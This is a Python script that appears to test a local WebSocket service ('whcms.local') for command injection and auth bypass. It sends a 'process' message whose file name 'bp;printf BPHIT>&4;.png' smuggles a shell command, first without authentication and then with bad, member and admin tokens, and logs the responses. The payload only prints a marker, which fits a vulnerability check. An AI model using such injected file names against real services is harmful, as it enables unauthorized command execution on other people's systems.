#!/usr/bin/env python3
import argparse
import json
import os
import socket
import struct
import time


def frame_text(text: str) -> bytes:
    data = text.encode()
    mask = b"Gate"
    if len(data) < 126:
        hdr = bytes([0x81, 0x80 | len(data)])
    else:
        hdr = bytes([0x81, 0x80 | 126]) + struct.pack(">H", len(data))
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data))


def recv_exact(sock, n):
    data = b""
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            return None
        data += chunk
    return data


def recv_frame(sock, timeout=0.8):
    sock.settimeout(timeout)
    try:
        h = recv_exact(sock, 2)
    except TimeoutError:
        return None
    if not h:
        return None
    b1, b2 = h
    n = b2 & 0x7F
    if n == 126:
        n = struct.unpack(">H", recv_exact(sock, 2))[0]
    elif n == 127:
        n = struct.unpack(">Q", recv_exact(sock, 8))[0]
    mask = recv_exact(sock, 4) if (b2 & 0x80) else b""
    data = recv_exact(sock, n) or b""
    if mask:
        data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
    return data.decode("utf-8", "replace")


def run_case(sock_path, label, messages, out):
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.connect(sock_path)
    s.sendall(
        b"GET /ws HTTP/1.1\r\n"
        b"Host: whcms.local\r\n"
        b"Upgrade: websocket\r\n"
        b"Connection: Upgrade\r\n"
        b"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
        b"Sec-WebSocket-Version: 13\r\n\r\n"
    )
    hs = b""
    while b"\r\n\r\n" not in hs and len(hs) < 8192:
        hs += s.recv(1024)
    print(json.dumps({"label": label, "kind": "handshake", "value": hs.decode("iso-8859-1", "replace")}), file=out, flush=True)
    ready = recv_frame(s, 0.8)
    if ready is not None:
        print(json.dumps({"label": label, "kind": "recv", "value": ready}), file=out, flush=True)
    for msg in messages:
        print(json.dumps({"label": label, "kind": "send", "value": msg}), file=out, flush=True)
        s.sendall(frame_text(msg))
        while True:
            got = recv_frame(s, 0.5)
            if got is None:
                break
            print(json.dumps({"label": label, "kind": "recv", "value": got}), file=out, flush=True)
    s.close()
    time.sleep(0.2)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--sock", required=True)
    ap.add_argument("--member-token", required=True)
    ap.add_argument("--admin-token", required=True)
    ap.add_argument("--out", required=True)
    args = ap.parse_args()

    process = json.dumps({"type": "process", "name": "bp;printf BPHIT>&4;.png"}, separators=(",", ":"))
    cases = [
        ("unauth_process", [process]),
        ("bad_auth_then_process", [json.dumps({"type": "auth", "token": "bad"}, separators=(",", ":")), process]),
        ("member_then_process", [json.dumps({"type": "auth", "token": args.member_token}, separators=(",", ":")), process]),
        ("admin_then_process", [json.dumps({"type": "auth", "token": args.admin_token}, separators=(",", ":")), process]),
    ]
    with open(args.out, "w", encoding="utf-8") as out:
        for label, messages in cases:
            run_case(args.sock, label, messages, out)


if __name__ == "__main__":
    main()
